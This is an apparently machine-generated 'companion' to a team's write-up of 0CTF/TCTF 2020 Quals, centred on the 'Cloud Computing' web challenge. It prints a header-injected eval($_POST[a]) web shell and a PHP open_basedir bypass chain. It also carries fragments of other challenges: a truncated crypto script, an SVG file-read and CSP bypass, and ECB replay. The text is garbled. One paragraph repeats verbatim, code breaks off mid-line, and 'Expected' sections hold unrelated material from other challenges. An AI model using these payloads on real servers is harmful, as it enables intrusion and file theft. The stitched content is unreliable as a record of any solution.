# 0CTF/TCTF 2020 Quals Writeup

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-839B4140F2437ACC`
> Repository: r3kapig/writeup
> Original path: 20200702-0ctf-quals/README.md
> Source: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20200702-0ctf-quals/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 20200702 0 CTF Quals
**Difficulty:** 

## Description

简单fuzz后，选择使用header来绕过并rce 加上error_reporting(-1)再scandir()得到报错发现有openbasedir和disable_function， 绕过一下： 然后readfile('/flag')发现是乱码，base64_encode(file_get_contents('/flag'))先转base64再本地转一下，file命令查看发现是gzip压缩包，解压出来一个文件系统 使用r-studio恢复数据得到flag

## Concept

简单fuzz后，选择使用header来绕过并rce 加上error_reporting(-1)再scandir()得到报错发现有openbasedir和disable_function， 绕过一下： 然后readfile('/flag')发现是乱码，base64_encode(file_get_contents('/flag'))先转base64再本地转一下，file命令查看发现是gzip压缩包，解压出来一个文件系统 使用r-studio恢复数据得到flag

## Objective

Reproduce the documented solution for 0CTF/TCTF 2020 Quals Writeup and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Misc/Cloud Computing
- Misc/Cloud Computing (command 2)
- Misc/Cloud Computing (command 3)
- emmm

## Tools

python, pwntools, gdb, file, docker, pycryptodome

## Phases

### analysis: Misc/Cloud Computing

简单fuzz后，选择使用header来绕过并rce 加上error_reporting(-1)再scandir()得到报错发现有openbasedir和disable_function， 绕过一下： 然后readfile('/flag')发现是乱码，base64_encode(file_get_contents('/flag'))先转base64再本地转一下，file命令查看发现是gzip压缩包，解压出来一个文件系统 使用r-studio恢复数据得到flag

```php
http://pwnable.org:47780/?action=upload&data=

header最后一个字段加上:eval($_POST[a]);
```

### analysis: Misc/Cloud Computing (command 2)

简单fuzz后，选择使用header来绕过并rce 加上error_reporting(-1)再scandir()得到报错发现有openbasedir和disable_function， 绕过一下： 然后readfile('/flag')发现是乱码，base64_encode(file_get_contents('/flag'))先转base64再本地转一下，file命令查看发现是gzip压缩包，解压出来一个文件系统 使用r-studio恢复数据得到flag

```php
error_reporting(E_ALL);mkdir('/var/www/html/sandbox/xxxxxxxxxxxx/AAA');chdir('/var/www/html/sandbox/xxxxxxxxxxxx/AAA');ini_set('open_basedir','..');chdir('..');chdir('..');chdir('..');chdir('..');chdir('..');chdir('..');chdir('..');chdir('..');chdir('..');ini_set('open_basedir','/');
```

### analysis: Misc/Cloud Computing (command 3)

简单fuzz后，选择使用header来绕过并rce 加上error_reporting(-1)再scandir()得到报错发现有openbasedir和disable_function， 绕过一下： 然后readfile('/flag')发现是乱码，base64_encode(file_get_contents('/flag'))先转base64再本地转一下，file命令查看发现是gzip压缩包，解压出来一个文件系统 使用r-studio恢复数据得到flag

Documented artifact:
Linux rev 1.0 ext2 filesystem data (mounted or unclean), UUID=d4d08581-e309-4c51-990b-6472ba249420 (large files)

### analysis: emmm

设res文件里的值为 (x_i, y_i) 假如能找到一组 (x1,y1),(x2,y2) 满足 x1*n=x2 (mod p)，且n比较小，就能够 O(n^2) 求解 k1 tmp0 = x * k0 % p tmp1 = tmp0 * c % m tmp2 = tmp1 * k1 % p K1 = 187692079449969593 invC = 1131579515458719391 def inv(x): return pow(x,P-2,P) def decrypt(y,K0,K1): global P,C,M ans = [] for t3 in range(5): x = (y * inv(K1) % P + P*t3) * invC % M * inv(K0) % P if encrypt_block(x)==y: ans.append(x) return ans import base64 import re url = "http://pwnable.org:2333/user/register" url_login = "http://pwnable.org:2

Documented artifact:
考虑 encrypt(n*x1)

tmp0 = (n*x1) * k0 % p = n * (x1 * k0 % p) - t1 * p   （0≤t1<n）
tmp1 = n * (x1 * k0 % p * c % m) + (-t1 * p * c) % m - t2 * m  （0≤t2≤n）
(模p意义下) y2 = tmp2 = n * y1 + ((-t1 * p * c) % m - t2 * m) * k1

枚举 t1,t2 就能解 k1

因为有 2^24 个x，所以有 2^48 组(x1,x2)，p有58位，n大概最小能到 2^12 左右

**Expected:** ### lottery
ecb重放。16字节一个block，替换前4个block。注意的是，会更换user的前一个byte，因此我们需要找到和我们的目标user第一个byte相同的用户。多开，爆破之。
...
由 func_handle 决定该节点的功能和向下遍历的方式，根节点为 `0x000271D0`
解决方法就是写个脚本把执行过程打印出来，然后看计算逻辑
最后解密脚本如下:
...
执行脚本：

### analysis: emmm (command 2)

设res文件里的值为 (x_i, y_i) 假如能找到一组 (x1,y1),(x2,y2) 满足 x1*n=x2 (mod p)，且n比较小，就能够 O(n^2) 求解 k1 tmp0 = x * k0 % p tmp1 = tmp0 * c % m tmp2 = tmp1 * k1 % p K1 = 187692079449969593 invC = 1131579515458719391 def inv(x): return pow(x,P-2,P) def decrypt(y,K0,K1): global P,C,M ans = [] for t3 in range(5): x = (y * inv(K1) % P + P*t3) * invC % M * inv(K0) % P if encrypt_block(x)==y: ans.append(x) return ans import base64 import re url = "http://pwnable.org:2333/user/register" url_login = "http://pwnable.org:2

Documented artifact:
### Wechat Generator

在svg转换为png图片的时候，可以向svg中插入image标签来读取任意文件，读取app.py得到secret路由

发现需要寻找到一个XSS，当将imagemagick转换的后缀名改为htm以后，得到一个html页面，可以插入html标签：

发现被CSP拦截，但是发现CSP没有限制meta标签的跳转，同时题目只需要alert(1)即可获得flag，故使用meta标签跳转到自己的vps上触发alert(1)，获得flag，src等参数的过滤可以通过双写绕过

``

### Happy_tree
整个程序的执行逻辑存储在一个树状的结构中（多叉树），其中每个节点的结构体如下所示：

**Expected:** ### lottery
ecb重放。16字节一个block，替换前4个block。注意的是，会更换user的前一个byte，因此我们需要找到和我们的目标user第一个byte相同的用户。多开，爆破之。
...
由 func_handle 决定该节点的功能和向下遍历的方式，根节点为 `0x000271D0`
解决方法就是写个脚本把执行过程打印出来，然后看计算逻辑
最后解密脚本如下:
...
执行脚本：

### analysis: emmm (command 3)

设res文件里的值为 (x_i, y_i) 假如能找到一组 (x1,y1),(x2,y2) 满足 x1*n=x2 (mod p)，且n比较小，就能够 O(n^2) 求解 k1 tmp0 = x * k0 % p tmp1 = tmp0 * c % m tmp2 = tmp1 * k1 % p K1 = 187692079449969593 invC = 1131579515458719391 def inv(x): return pow(x,P-2,P) def decrypt(y,K0,K1): global P,C,M ans = [] for t3 in range(5): x = (y * inv(K1) % P + P*t3) * invC % M * inv(K0) % P if encrypt_block(x)==y: ans.append(x) return ans import base64 import re url = "http://pwnable.org:2333/user/register" url_login = "http://pwnable.org:2

Documented artifact:
### Simple Curve

We implemented this attack method https://www.math.uwaterloo.ca/~ajmeneze/publications/hyperelliptic.pdf

The calc() is giving us order part and then inverse mod.

**Expected:** ### lottery
ecb重放。16字节一个block，替换前4个block。注意的是，会更换user的前一个byte，因此我们需要找到和我们的目标user第一个byte相同的用户。多开，爆破之。
...
由 func_handle 决定该节点的功能和向下遍历的方式，根节点为 `0x000271D0`
解决方法就是写个脚本把执行过程打印出来，然后看计算逻辑
最后解密脚本如下:
...
执行脚本：

## Source

- Repository: `r3kapig/writeup`
- Path: `20200702-0ctf-quals/README.md`
- Commit: `619a9df412a98292627d4be46010065fe09f50b5`
- URL: https://github.com/r3kapig/writeup/blob/619a9df412a98292627d4be46010065fe09f50b5/20200702-0ctf-quals/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
